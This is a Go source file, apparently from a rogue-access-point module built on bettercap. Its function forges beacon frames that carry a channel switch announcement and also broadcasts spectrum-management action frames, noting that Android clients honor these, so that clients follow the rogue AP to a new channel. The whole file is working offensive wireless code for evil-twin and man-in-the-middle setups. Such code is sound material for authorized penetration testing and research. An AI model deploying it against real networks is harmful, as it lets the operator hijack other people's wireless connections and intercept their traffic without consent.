package rogue

import (
	"fmt"
	"time"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket/layers"
)

// SendCSA announces that the rogue AP is moving to newChannel and returns
// the number of frames sent. Both CSA beacons and spectrum-management action
// frames are emitted, because clients that ignore the IE in beacons commonly
// honor the action frame (Android). The caller is responsible for retuning
// the radio and calling SetChannel after this returns.
func (ap *RogueAP) SendCSA(newChannel, rounds int, interval time.Duration) (int, error) {
	if newChannel < 1 || newChannel > 255 || network.Dot11Chan2Freq(newChannel) == 0 {
		return 0, fmt.Errorf("%d is not a valid wifi channel", newChannel)
	}
	current := ap.Channel()
	if newChannel == current {
		return 0, fmt.Errorf("the rogue AP is already on channel %d", current)
	}
	if ap.tx == nil {
		return 0, fmt.Errorf("rogue AP transport is unavailable")
	}
	if rounds <= 0 {
		rounds = 1
	}

	csa := packets.Dot11Info(layers.Dot11InformationElementIDSwitchChannelAnnounce,
		[]byte{0, byte(newChannel), 1})
	enc := ap.securityFor(ap.cfg.SSID) != EncryptionOpen
	rsn := ap.rsnIEFor(ap.cfg.SSID)

	sent := 0
	var lastErr error
	for i := 0; i < rounds && ap.isRunning(); i++ {
		if err, pkt := packets.NewDot11Beacon(packets.Dot11ApConfig{
			SSID:               ap.displaySSID(ap.cfg.SSID),
			BSSID:              ap.cfg.BSSID,
			Channel:            current,
			Encryption:         enc,
			CustomRSN:          rsn,
			SpectrumManagement: true,
		}, uint16(i), csa); err != nil {
			lastErr = err
		} else if err := ap.sendBestEffort(nil, pkt); err != nil {
			lastErr = err
		} else {
			sent++
		}

		if err, pkt := packets.NewDot11CSAAction(network.BroadcastHw, ap.cfg.BSSID, newChannel, uint16(i)); err != nil {
			lastErr = err
		} else if err := ap.sendBestEffort(nil, pkt); err != nil {
			lastErr = err
		} else {
			sent++
		}

		if interval > 0 && i+1 < rounds {
			time.Sleep(interval)
		}
	}
	if sent == 0 {
		if lastErr != nil {
			return 0, fmt.Errorf("could not send channel switch announcement: %w", lastErr)
		}
		return 0, fmt.Errorf("could not send channel switch announcement")
	}
	return sent, nil
}
